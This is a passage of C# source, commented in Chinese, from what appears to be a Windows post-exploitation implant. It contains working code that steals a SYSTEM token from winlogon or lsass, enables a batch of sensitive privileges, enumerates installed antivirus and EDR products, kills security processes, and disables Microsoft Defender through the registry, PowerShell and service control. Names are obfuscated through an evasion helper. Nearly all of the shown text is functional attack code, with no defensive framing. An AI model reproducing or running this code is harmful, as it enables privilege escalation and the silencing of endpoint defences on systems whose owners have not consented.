        /// 从高权限进程（默认 winlogon.exe）复制 token，以 SYSTEM 身份起新进程。
        ///
        /// 与 UAC 绕过的区别：UAC 绕过只是从中完整性升到高完整性，还是管理员；
        /// token 窃取直接从 SYSTEM 进程复制 token，一步到 SYSTEM。
        ///
        /// 前置条件：管理员 + SeDebugPrivilege（EnablePriv 已自动开）。
        /// 局限：需要能打开目标进程，PPL 保护的进程打不开。
        /// </summary>
        public static string StealToken(int pid, string cmdline)
        {
            if (!Evasion.IsElv()) return "需要管理员权限（SeDebugPrivilege）";
            EnablePriv("SeDebugPrivilege");

            var log = new StringBuilder();
            if (pid <= 0)
            {
                pid = FindPidByName(D(YjStringsCred.K105));        // winlogon.exe
                if (pid <= 0) pid = FindPidByName(D(YjStringsCred.K08));  // lsass.exe
            }
            if (pid <= 0) return "找不到可用于窃取 token 的 SYSTEM 进程";

            if (cmdline == null || cmdline.Length == 0)
                cmdline = SysExe("cmd.exe") + " /c whoami /priv";
            log.AppendLine("源进程 pid = " + pid);
            log.AppendLine("命令 = " + cmdline);

            const uint PROCESS_QUERY_INFORMATION = 0x0400;
            const uint TOKEN_DUPLICATE = 0x0002;
            const uint TOKEN_ASSIGN_PRIMARY = 0x0001;
            const uint TOKEN_QUERY = 0x0008;
            const uint MAXIMUM_ALLOWED = 0x02000000;
            const int SecurityImpersonation = 2;
            const int TokenPrimary = 1;
            const uint CREATE_NEW_CONSOLE = 0x00000010;

            IntPtr hProc = IntPtr.Zero, hTok = IntPtr.Zero, hDup = IntPtr.Zero;
            try
            {
                hProc = OpenProcess(PROCESS_QUERY_INFORMATION, false, pid);
                if (hProc == IntPtr.Zero)
                    return "OpenProcess 失败（错误码 " + Marshal.GetLastWin32Error() +
                           "，可能被 PPL 保护）";

                if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY,
                                      out hTok))
                    return "OpenProcessToken 失败（错误码 " + Marshal.GetLastWin32Error() + "）";

                if (!DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, IntPtr.Zero,
                                      SecurityImpersonation, TokenPrimary, out hDup))
                    return "DuplicateTokenEx 失败（错误码 " + Marshal.GetLastWin32Error() + "）";

                var si = new SI();
                si.cb = Marshal.SizeOf(typeof(SI));
                PI pi;
                bool ok = CreateProcessAsUserW(hDup, null, cmdline,
                                               IntPtr.Zero, IntPtr.Zero, false,
                                               CREATE_NEW_CONSOLE, IntPtr.Zero, null,
                                               ref si, out pi);
                if (!ok)
                {
                    int err = Marshal.GetLastWin32Error();
                    return "CreateProcessAsUser 失败（错误码 " + err + "）\n" +
                           "提示：需要 SeAssignPrimaryTokenPrivilege + SeIncreaseQuotaPrivilege，" +
                           "当前 token 可能受限。";
                }
                log.AppendLine("新进程 pid = " + pi.dwProcessId + "（SYSTEM 身份）");
                try { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); } catch (Exception) { }
                log.AppendLine();
                log.AppendLine("验证: ps 里看该进程的 User 列应为 SYSTEM");
            }
            catch (Exception ex)
            {
                return "token 窃取异常: " + ex.GetType().Name + ": " + ex.Message;
            }
            finally
            {
                if (hDup != IntPtr.Zero) CloseHandle(hDup);
                if (hTok != IntPtr.Zero) CloseHandle(hTok);
                if (hProc != IntPtr.Zero) CloseHandle(hProc);
            }
            return log.ToString().Trim();
        }

        // ================================================== ⑪ 提权助手 ==
        /// <summary>启用本进程的某个特权（SeDebugPrivilege 等）。</summary>
        public static bool EnablePriv(string name)
        {
            IntPtr hTok = IntPtr.Zero;
            try
            {
                if (!OpenProcessToken(Process.GetCurrentProcess().Handle,
                                      0x0020 | 0x0008, out hTok))   // ADJUST | QUERY
                    return false;
                LUID luid;
                if (!LookupPrivilegeValueA(null, name, out luid)) return false;
                var tp = new TP();
                tp.Count = 1;
                tp.Luid = luid;
                tp.Attr = 0x00000002;                                  // SE_PRIVILEGE_ENABLED
                bool ok = AdjustTokenPrivileges(hTok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
                return ok && Marshal.GetLastWin32Error() == 0;
            }
            catch (Exception) { return false; }
            finally { if (hTok != IntPtr.Zero) CloseHandle(hTok); }
        }

        /// <summary>
        /// 一次性把凭据/持久化相关的高价值特权全打开。
        /// 这是后面所有「需要特权」动作的前置步骤。
        /// </summary>
        public static string PrivAll()
        {
            string[] list = {
                "SeDebugPrivilege", "SeBackupPrivilege", "SeRestorePrivilege",
                "SeTakeOwnershipPrivilege", "SeLoadDriverPrivilege",
                "SeImpersonatePrivilege", "SeAssignPrimaryTokenPrivilege",
                "SeIncreaseQuotaPrivilege", "SeTcbPrivilege", "SeShutdownPrivilege",
                "SeSecurityPrivilege",
            };
            var sb = new StringBuilder();
            sb.AppendLine("特权提升结果（需要管理员，非管理员只有个别能成功）：");
            int ok = 0;
            foreach (string p in list)
            {
                bool r = EnablePriv(p);
                if (r) ok++;
                sb.AppendLine("  " + (r ? "[OK]   " : "[FAIL] ") + p);
            }
            sb.AppendLine();
            sb.AppendLine("成功 " + ok + " / " + list.Length);
            sb.AppendLine("当前身份: " + (Evasion.IsElv() ? "管理员" : "普通用户") +
                          " / " + Environment.UserName);
            return sb.ToString().Trim();
        }

        // ============================================ ⑫ 安全产品枚举 ==
        /// <summary>
        /// 枚举这台机器上装了哪些安全产品。三条数据源交叉验证，避免单一来源
        /// 被 EDR 屏蔽：
        ///   ① root\SecurityCenter2 的 AntiVirusProduct（注册表聚合）
        ///   ② 运行中的进程名匹配 EDR 名单
        ///   ③ 内核驱动服务匹配
        /// </summary>
        public static string AvScan()
        {
            var sb = new StringBuilder();

            // ① SecurityCenter2（只列「真正在防护」的产品，productState 解析）
            sb.AppendLine("===== ① SecurityCenter2 =====");
            string ps = "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct " +
                        "-ErrorAction SilentlyContinue | ForEach-Object { " +
                        "$_.displayName + ' | ' + $_.productState }";
            string o1 = Util.RunCapture(PsExe(),
                "-NoProfile -ExecutionPolicy Bypass -Command \"" + ps + "\"", 25000);
            sb.AppendLine(o1.Trim().Length == 0 ? "（无 / 被屏蔽）" : o1.Trim());

            // ② 进程匹配
            sb.AppendLine();
            sb.AppendLine("===== ② 运行中的安全进程 =====");
            string[] names = Evasion.Sp(YjStringsCred.K163);
            var procs = Process.GetProcesses();
            int found = 0;
            foreach (Process p in procs)
            {
                string n;
                try { n = p.ProcessName.ToLowerInvariant(); }
                catch (Exception) { continue; }
                foreach (string t in names)
                {
                    if (t.Length < 3) continue;
                    if (n.IndexOf(t) >= 0)
                    {
                        int pid = 0;
                        try { pid = p.Id; } catch (Exception) { }
                        sb.AppendLine("  " + p.ProcessName + "  (pid " + pid + ")");
                        found++;
                        break;
                    }
                }
            }
            if (found == 0) sb.AppendLine("（未发现名单内进程）");

            // ③ Defender 专项
            sb.AppendLine();
            sb.AppendLine("===== ③ Windows Defender 状态 =====");
            string o3 = Util.RunCapture(PsExe(),
                "-NoProfile -ExecutionPolicy Bypass -Command \"" +
                "(Get-MpComputerStatus).RealTimeProtectionEnabled; " +
                "(Get-MpComputerStatus).AntivirusEnabled; " +
                "(Get-MpPreference).ExclusionPath\"", 25000);
            sb.AppendLine(o3.Trim().Length == 0 ? "（无输出 / 未安装）" : o3.Trim());

            return sb.ToString().Trim();
        }

        // ============================================ ⑬ 终止安全产品 ==
        /// <summary>
        /// 按名单终止安全产品进程。现实预期：
        ///   * Defender 的核心 MsMpEng 受 PPL 保护，TerminateProcess 返回拒绝
        ///     访问，只能靠 defenderkill 改注册表 + 重启，或卸载。
        ///   * 第三方 EDR 的守护进程一般有双进程互保（杀一个另一个拉起），单次
        ///     kill 基本无效，需要「同时杀 + 禁用服务」。
        ///   * 所以本命令的实际价值是杀掉非 PPL 的辅助进程（UI、扫描器），为
        ///     后续改配置 / 删文件争取时间窗口。
        /// </summary>
        public static string AvKill(bool dryRun)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            EnablePriv("SeDebugPrivilege");

            var sb = new StringBuilder();
            string[] names = Evasion.Sp(YjStringsCred.K163);
            var procs = Process.GetProcesses();
            int killed = 0, denied = 0;

            sb.AppendLine(dryRun ? "===== 预演（不实际终止）=====" : "===== 终止安全进程 =====");
            foreach (Process p in procs)
            {
                string n;
                int pid;
                try { n = p.ProcessName.ToLowerInvariant(); pid = p.Id; }
                catch (Exception) { continue; }

                bool hit = false;
                foreach (string t in names)
                {
                    if (t.Length < 3) continue;
                    if (n.IndexOf(t) >= 0) { hit = true; break; }
                }
                if (!hit) continue;
                if (pid == Process.GetCurrentProcess().Id) continue;

                if (dryRun) { sb.AppendLine("  [WOULD KILL] " + p.ProcessName + " (pid " + pid + ")"); continue; }

                try
                {
                    p.Kill();
                    p.WaitForExit(3000);
                    sb.AppendLine("  [KILLED] " + p.ProcessName + " (pid " + pid + ")");
                    killed++;
                }
                catch (Exception ex)
                {
                    sb.AppendLine("  [DENIED] " + p.ProcessName + " (pid " + pid + ") : " +
                                  ex.GetType().Name);
                    denied++;
                }
            }

            sb.AppendLine();
            sb.AppendLine("终止 " + killed + " 个，拒绝 " + denied + " 个");
            if (denied > 0)
            {
                sb.AppendLine();
                sb.AppendLine("被拒绝的基本都是 PPL 保护的进程（Defender / EDR 核心）。");
                sb.AppendLine("PPL 进程用户态无解，只能：");
                sb.AppendLine("  * defenderkill 改注册表后重启");
                sb.AppendLine("  * 用自带卸载程序（需要 Tamper Protection 先关）");
                sb.AppendLine("  * 内核驱动强杀（需要加载自签驱动，会触发 HVCI 告警）");
            }
            return sb.ToString().Trim();
        }

        // ============================================ ⑭ Defender 关闭 ==
        /// <summary>
        /// 关闭 Defender 的实时防护。三条路径逐级加码：
        ///   ① 注册表 DisableAntiSpyware=1（组策略优先级，Win10 1903 后常被忽略）
        ///   ② Set-MpPreference 逐项关（需要 Tamper Protection 已关）
        ///   ③ 直接停服务 WinDefend（受 PPL 保护，通常失败）
        ///
        /// Win10 20H1+ 开了 Tamper Protection 之后以上三条都会被拒，唯一可行
        /// 路径是关 Tamper Protection → 改注册表 → 重启，而关 Tamper Protection
        /// 只能手动在 UI 里点，或被域策略下发。
        /// </summary>
        public static string DefenderKill(bool restore)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            var sb = new StringBuilder();

            // ① 策略注册表
            try
            {
                using (RegistryKey k = Registry.LocalMachine.CreateSubKey(
                    D(YjStringsCred.K127)))                                // Policies\...\Defender
                {
                    if (k != null)
                    {
                        k.SetValue(D(YjStringsCred.K126), restore ? 0 : 1, RegistryValueKind.DWord);
                        sb.AppendLine("① 策略 DisableAntiSpyware = " + (restore ? "0" : "1"));
                    }
                }
            }
            catch (Exception ex) { sb.AppendLine("① 策略写入失败: " + ex.Message); }

            // ② Set-MpPreference 逐项
            if (!restore)
            {
                string cmd = D(YjStringsCred.K125);                        // 一长串 Set-MpPreference
                string o = Util.RunCapture(PsExe(),
                    "-NoProfile -ExecutionPolicy Bypass -Command \"" + cmd + "\" 2>&1", 30000);
                sb.AppendLine("② Set-MpPreference : " +
                              (o.Trim().Length == 0 ? "已执行" : o.Trim()));
            }
            else
            {
                string o = Util.RunCapture(PsExe(),
                    "-NoProfile -ExecutionPolicy Bypass -Command \"" +
                    "Set-MpPreference -DisableRealtimeMonitoring $false " +
                    "-DisableBehaviorMonitoring $false -DisableIOAVProtection $false " +
                    "-DisableScriptScanning $false\" 2>&1", 30000);
                sb.AppendLine("② 恢复默认 : " + (o.Trim().Length == 0 ? "已执行" : o.Trim()));
            }

            // ③ 停服务（预期失败，但值得一试）
            string sc = SysExe("sc.exe");
            string o3 = Util.RunCapture(sc, restore ? "start WinDefend" : "stop WinDefend", 20000);
            sb.AppendLine("③ sc " + (restore ? "start" : "stop") + " WinDefend : " +
                          (o3.Trim().Length == 0 ? "已执行" : o3.Trim()));

            sb.AppendLine();
            if (restore)
                sb.AppendLine("已尝试恢复 Defender 默认配置。");
            else
            {
                sb.AppendLine("如果上面出现「拒绝访问 / Tamper Protection」，说明防护没关掉。");
                sb.AppendLine("Win10 20H1+ 必须先在「Windows 安全中心 → 病毒和威胁防护 →");
                sb.AppendLine("管理设置」里手动关闭「篡改防护」，本命令才有实际效果。");
            }
            return sb.ToString().Trim();
        }

        // ============================================ ⑮ 进程名 → PID ==
        /// <summary>按进程名（不含 .exe 也可）查 PID，返回第一个匹配。</summary>
        public static int FindPidByName(string name)
        {
            if (name == null || name.Length == 0) return 0;
            string want = name.ToLowerInvariant();
            if (want.EndsWith(".exe")) want = want.Substring(0, want.Length - 4);
            try
            {
                foreach (Process p in Process.GetProcesses())
                {
                    try
                    {
                        if (p.ProcessName.ToLowerInvariant() == want) return p.Id;
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            return 0;
        }
    }
}
